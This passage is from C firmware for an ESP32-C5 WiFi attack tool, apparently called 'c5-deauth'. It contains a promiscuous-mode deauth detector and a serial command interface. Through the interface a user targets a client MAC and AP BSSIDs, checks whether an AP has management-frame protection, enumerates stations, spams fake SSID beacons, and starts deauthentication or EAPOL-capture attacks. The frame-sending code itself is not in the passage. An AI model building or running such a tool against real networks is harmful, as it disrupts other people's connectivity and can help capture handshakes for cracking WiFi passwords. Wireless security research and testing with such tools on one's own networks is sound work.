        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(det_rx);
    esp_wifi_set_promiscuous(true);
    int i = 0;
    uint32_t last_flush = (uint32_t)(esp_timer_get_time() / 1000);
    while (s_detect_run) {
        set_band_for_channel(chans[i]);
        esp_wifi_set_channel(chans[i], WIFI_SECOND_CHAN_NONE);
        for (int k = 0; k < 10 && s_detect_run; k++) {
            vTaskDelay(pdMS_TO_TICKS(20));
        }
        i = (i + 1) % (int)(sizeof(chans) / sizeof(chans[0]));
        uint32_t now = (uint32_t)(esp_timer_get_time() / 1000);
        if (now - last_flush >= 1000) {
            last_flush = now;
            det_flush();
        }
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    s_detect_task = NULL;
    vTaskDelete(NULL);
}

int deauth_detect_start(void)
{
    if (s_attack) {
        return -1;
    }
    if (s_detect_run) {
        return 0;
    }
    deauth_watch_stop();
    deauth_stations_stop();
    s_det_count = 0;
    memset(s_det, 0, sizeof(s_det));
    s_detect_run = true;
    if (xTaskCreate(detect_task, "detect", 4096, NULL, 4, &s_detect_task) != pdPASS) {
        s_detect_run = false;
        return -2;
    }
    return 0;
}

void deauth_detect_stop(void)
{
    s_detect_run = false;
}

bool deauth_detect_active(void)
{
    return s_detect_run;
}

/* ------------------------------------------------------------------ */
/* Housekeeping                                                       */
/* ------------------------------------------------------------------ */

int deauth_set_txpower(int v)
{
    if (v < 0 || v > 80) {
        return -1;
    }
    s_txpower = v;
    esp_wifi_set_max_tx_power(v);
    return 0;
}

int deauth_txpower(void)
{
    return s_txpower;
}

void deauth_set_guard(bool stop_on_disconnect)
{
    s_stop_on_disconnect = stop_on_disconnect;
}

bool deauth_guard(void)
{
    return s_stop_on_disconnect;
}

void deauth_reboot(void)
{
    vTaskDelay(pdMS_TO_TICKS(100));
    esp_restart();
}

void deauth_channels_json(char *out, size_t cap)
{
    static const int chans[] = {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
                                36, 40, 44, 48, 52, 56, 60, 64,
                                149, 153, 157, 161, 165};
    int n = snprintf(out, cap, "{\"ok\":true,\"ch\":[");
    for (size_t i = 0; i < sizeof(chans) / sizeof(chans[0]) && (size_t)n < cap - 16; i++) {
        n += snprintf(out + n, cap - (size_t)n, "%s%d", i ? "," : "", chans[i]);
    }
    snprintf(out + n, cap - (size_t)n, "]}");
}

const char *deauth_version(void)
{
    return "c5-app 2.0";
}

static void print_help(void)
{
    printf("commands:\n");
    printf("  scan                 scan APs (2.4G + 5G)\n");
    printf("  findsta <mac> [ch..] find client's AP BSSID/channel (optional channels)\n");
    printf("  rsn <bssid>          read the AP's RSN/PMF capabilities\n");
    printf("  target <mac>         set client MAC\n");
    printf("  bssid <mac> [ch]     add AP BSSID with optional channel\n");
    printf("  clear                clear BSSID list\n");
    printf("  ch <channel>         set channel (1-13, 36-165)\n");
    printf("  beaconspam <ssid,..> experimental (may not transmit on C5)\n");
    printf("  beaconspam auto <n>  experimental; generate n fake SSIDs\n");
    printf("  stopbeacons          stop fake SSID beacons\n");
    printf("  eapol / deauth       select attack mode (default deauth)\n");
    printf("  start / stop         start or stop the selected attack\n");
    printf("  status               show config\n");
}

static int read_line(char *buf, int cap)
{
    int n = 0;
    while (1) {
        int ch = fgetc(stdin);
        if (ch == EOF) {
            vTaskDelay(pdMS_TO_TICKS(20));
            continue;
        }
        if (ch == '\r' || ch == '\n') {
            printf("\n");
            break;
        }
        if (ch == 0x7f || ch == 0x08) {
            if (n > 0) {
                n--;
                printf("\b \b");
            }
            continue;
        }
        if (n < cap - 1) {
            buf[n++] = (char)ch;
            putchar(ch);
        }
    }
    buf[n] = '\0';
    return n;
}

static void cli_task(void *arg)
{
    char line[320];
    printf("\nc5-deauth ready\n");
    print_help();
    printf("c5> ");
    fflush(stdout);

    while (1) {
        if (read_line(line, sizeof(line)) == 0) {
            printf("c5> ");
            fflush(stdout);
            continue;
        }
        char *p = line;
        while (*p == ' ') {
            p++;
        }

        if (!strncmp(p, "help", 4)) {
            print_help();
        } else if (!strncmp(p, "scan", 4)) {
            do_scan();
        } else if (!strncmp(p, "findsta ", 8)) {
            if (s_attack) {
                printf("stop attack first\n");
            } else if (s_beacon_run) {
                printf("stop beacons first\n");
            } else {
                char macbuf[32] = {0};
                char chbuf[64] = {0};
                int n = sscanf(p + 8, "%31s %63s", macbuf, chbuf);
                uint8_t mac[6];
                if (n >= 1 && parse_mac(macbuf, mac)) {
                    uint8_t sel[16];
                    int nsel = 0;
                    if (n >= 2) {
                        char *cp = chbuf;
                        while (cp && *cp && nsel < 16) {
                            char *end = NULL;
                            long v = strtol(cp, &end, 10);
                            if (end == cp) {
                                break;
                            }
                            if (v > 0 && v < 200) {
                                sel[nsel++] = (uint8_t)v;
                            }
                            cp = (*end == ',') ? end + 1 : NULL;
                        }
                    }
                    do_findsta(mac, nsel ? sel : NULL, nsel);
                } else {
                    printf("bad mac\n");
                }
            }
        } else if (!strncmp(p, "rsn ", 4)) {
            if (s_attack) {
                printf("stop attack first\n");
            } else if (s_beacon_run) {
                printf("stop beacons first\n");
            } else {
                char macbuf[32];
                int ch = s_channel;
                int n = sscanf(p + 4, "%31s %d", macbuf, &ch);
                uint8_t mac[6];
                if (n >= 1 && parse_mac(macbuf, mac)) {
                    char akm[128];
                    int mfpc = 0, mfpr = 0;
                    if (deauth_rsn(mac, ch, akm, sizeof(akm), &mfpc, &mfpr) == 0) {
                        printf("RSN %02X:%02X:%02X:%02X:%02X:%02X akm=%s mfpc=%d mfpr=%d pmf=%d\n",
                               mac[0], mac[1], mac[2], mac[3], mac[4], mac[5],
                               akm, mfpc, mfpr, (mfpc || mfpr) ? 1 : 0);
                    } else {
                        printf("no beacon from %02X:%02X:%02X:%02X:%02X:%02X on ch %d\n",
                               mac[0], mac[1], mac[2], mac[3], mac[4], mac[5], ch);
                    }
                } else {
                    printf("bad mac\n");
                }
            }
        } else if (!strncmp(p, "stations", 8)) {
            if (s_attack) {
                printf("stop attack first\n");
            } else if (deauth_stations_start_ch(atoi(p + 8)) != 0) {
                printf("cannot start stations\n");
            } else {
                vTaskDelay(pdMS_TO_TICKS(12000));
                deauth_stations_stop();
                int n = deauth_station_count();
                printf("stations: %d found\n", n);
                for (int i = 0; i < n; i++) {
                    uint8_t m[6], b[6];
                    int rssi = 0, ch = 0;
                    char ss[40];
                    if (!deauth_get_station(i, m, b, &rssi, &ch, ss, sizeof(ss))) {
                        continue;
                    }
                    printf("  %02X:%02X:%02X:%02X:%02X:%02X -> %02X:%02X:%02X:%02X:%02X:%02X ch%d %ddBm %s\n",
                           m[0], m[1], m[2], m[3], m[4], m[5],
                           b[0], b[1], b[2], b[3], b[4], b[5], ch, rssi, ss);
                }
            }
        } else if (!strncmp(p, "target clear", 12)) {
            deauth_clear_target();
            printf("target cleared\n");
        } else if (!strncmp(p, "target ", 7)) {
            if (deauth_set_target(p + 7) == 0) {
                printf("target set\n");
            } else {
                printf("bad mac\n");
            }
        } else if (!strncmp(p, "bcast ", 6)) {
            deauth_set_bcast(!strcmp(p + 6, "on"));
            printf("bcast %s\n", deauth_bcast() ? "on" : "off");
        } else if (!strncmp(p, "bssid ", 6)) {
            char macbuf[32];
            int ch = 0;
            int n = sscanf(p + 6, "%31s %d", macbuf, &ch);
            int rc = (n >= 1) ? deauth_add_bssid_ch(macbuf, ch) : -1;
            if (rc == 0) {
                printf("bssid added (%d) ch %d\n", s_bssid_count, s_bssid_ch[s_bssid_count - 1]);
            } else if (rc == -3) {
                printf("bssid must be on the AP channel (%d); run `ap off` first\n", s_channel);
            } else if (rc == -2) {
                printf("bssid list full\n");
            } else {
                printf("bad mac\n");
            }
        } else if (!strncmp(p, "ap ", 3)) {
            if (!strcmp(p + 3, "off") || !strcmp(p + 3, "0")) {
                printf("%s\n", deauth_set_ap_enabled(0) == 0 ? "ap off, radio free" : "stop attack first");
            } else {
                printf("%s\n", deauth_set_ap_enabled(1) == 0 ? "ap on" : "stop attack first");
            }
        } else if (!strncmp(p, "clear", 5)) {
            deauth_clear_bssids();
            printf("cleared\n");
        } else if (!strncmp(p, "ch ", 3)) {
            int rc = deauth_set_channel(atoi(p + 3));
            if (rc == 0) {
                printf("ch %d\n", s_channel);
            } else if (rc == -2) {
                printf("stop attack first\n");
            } else {
                printf("bad channel (1-13, 36-165)\n");
            }
        } else if (!strncmp(p, "beaconspam ", 11)) {
            start_beacons(s_channel, p + 11);
        } else if (!strncmp(p, "stopbeacons", 11)) {
            stop_beacons();
        } else if (!strncmp(p, "eapol", 5)) {
            s_eapol = true;
            printf("mode eapol\n");
        } else if (!strncmp(p, "deauth", 6)) {
            s_eapol = false;
            printf("mode deauth\n");
        } else if (!strncmp(p, "start", 5)) {
            int rc = deauth_start_attack();
            if (rc == -1) {
                printf("set target and at least one bssid first\n");
            } else if (rc == -2) {
                printf("already running\n");
            } else if (rc == -3) {
                printf("stop beacons first\n");
            } else if (rc != 0) {
                printf("start failed\n");
            }
        } else if (!strncmp(p, "stop", 4)) {
            deauth_stop_attack();
            printf("stopping\n");
        } else if (!strncmp(p, "status", 6)) {
            printf("target %02X:%02X:%02X:%02X:%02X:%02X, bssids %d, ch %d, running %d, mode %s\n",
                   s_target[0], s_target[1], s_target[2], s_target[3], s_target[4], s_target[5],
                   s_bssid_count, s_channel, s_attack, s_eapol ? "eapol" : "deauth");
            printf("beacons running %d, ssids %d, ch %d\n",
                   s_beacon_run, s_fake_count, s_beacon_ch);
        } else {
            printf("unknown command; type help\n");
        }
        printf("c5> ");
        fflush(stdout);
    }
}

void app_main(void)
{
    wifi_init();
    tsens_init();
    ble_console_start();
    xTaskCreate(cli_task, "cli", 4096, NULL, 5, NULL);
}
